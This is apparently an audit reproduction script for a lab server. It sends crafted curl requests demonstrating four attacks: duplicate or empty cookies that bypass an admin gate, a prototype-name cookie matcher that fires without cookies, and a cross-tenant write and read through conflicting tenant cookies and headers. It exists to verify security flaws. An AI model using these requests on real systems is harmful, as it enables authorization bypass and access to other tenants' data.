#!/usr/bin/env bash
# The four attacks this branch gives a client, run against a lab port.
# Usage: ./audit/repro/attacks.sh [port]   (default 3210, needs audit/lab.sh up)
set -euo pipefail
PORT=${1:-3210}
OPS_KEY=${OPS_KEY:-inner-zone-9f2c}

main() {
  python3 -c '
import re, sys
body = sys.stdin.read()
block = re.search(r"<main>(.*?)</main>", body, re.S)
if block is None:
    print(body.strip())
else:
    print(re.sub(r"<!--.*?-->", "", re.sub(r"<[^>]*>", "", block.group(1))).strip())
'
}

curl -s -X POST -H "x-internal-key: $OPS_KEY" "http://127.0.0.1:$((PORT + 50))/reset" >/dev/null

echo "# 1. the matcher reads the first cookie, the page reads the last"
printf '   Cookie: role=evil; role=admin        -> '
curl -s -H 'Cookie: role=evil; role=admin' "http://127.0.0.1:$PORT/gated" | main
printf '   Cookie: role=admin (the honest one)  -> '
curl -s -H 'Cookie: role=admin' "http://127.0.0.1:$PORT/gated" | main

echo
echo "# 2. an empty copy is present to a matcher and absent to cookies()"
printf '   Cookie: role=                        -> '
curl -s -H 'Cookie: role=' "http://127.0.0.1:$PORT/gated" | main

echo
echo "# 3. a matcher keyed on a prototype name fires for a client with no cookies"
printf '   no Cookie header at all              -> '
curl -s "http://127.0.0.1:$PORT/admin/auth" | main
printf '   Cookie: constructor=                 -> '
curl -s -H 'Cookie: constructor=' "http://127.0.0.1:$PORT/admin/auth" | main

echo
echo "# 4. a write lands in another tenant, and that tenant then reads it"
printf '   POST tenant=evil; tenant=acme, x-tenant: victim -> '
curl -s -X POST -H 'Cookie: tenant=evil; tenant=acme' -H 'x-tenant: victim' \
  --data 'attacker-row' "http://127.0.0.1:$PORT/api/orders"
echo
printf '   GET  as the victim, tenant=acme; tenant=victim   -> '
curl -s -H 'Cookie: tenant=acme; tenant=victim' "http://127.0.0.1:$PORT/api/orders"
echo
